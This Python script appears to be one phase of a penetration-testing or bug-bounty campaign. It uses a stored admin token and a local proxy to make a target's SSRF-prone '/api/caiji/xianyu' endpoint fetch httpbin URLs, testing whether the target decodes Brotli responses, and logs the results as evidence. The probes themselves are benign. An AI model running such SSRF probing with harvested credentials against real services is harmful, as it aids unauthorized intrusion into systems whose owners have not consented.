#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase28: does the target's SSRF fetch client (caiji) decompress Brotli responses?

POST /api/caiji/xianyu {"url": https://httpbin.org/brotli} -> if br is decoded, we get a parse/采集 result;
if not, node-fetch/zlib errors (incorrect header check / invalid brotli stream / unexpected end).
Control: https://httpbin.org/json (identity).
"""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client as bc

PROXY = "http://127.0.0.1:7897"
EV = os.path.join(HERE, "evidence")
os.makedirs(EV, exist_ok=True)
OUT = os.path.join(EV, "p28_caiji_brotli_%s.json" % time.strftime("%Y%m%d_%H%M%S"))
admin = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()

log = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "proxy": PROXY, "steps": []}
def call(name, path, body, show=420):
    r = bc.send("POST", path, token=admin, json_body=body, proxy=PROXY, timeout=40)
    raw = r.get("body") or b""
    try:
        j = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        j = raw[:show].decode("utf-8", "replace")
    rec = {"name": name, "path": path, "body": body, "status": r.get("status"), "ms": r.get("ms"), "resp": j}
    log["steps"].append(rec)
    print(name, "->", r.get("status"), r.get("ms"), "ms |", json.dumps(j, ensure_ascii=False)[:show], flush=True)
    json.dump(log, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    time.sleep(1.6)
    return j

call("caiji_httpbin_json_control", "/api/caiji/xianyu", {"url": "https://httpbin.org/json"})
call("caiji_httpbin_brotli", "/api/caiji/xianyu", {"url": "https://httpbin.org/brotli"})
call("caiji_httpbingo_brotli", "/api/caiji/xianyu", {"url": "https://httpbingo.org/brotli"})
print("saved", OUT)
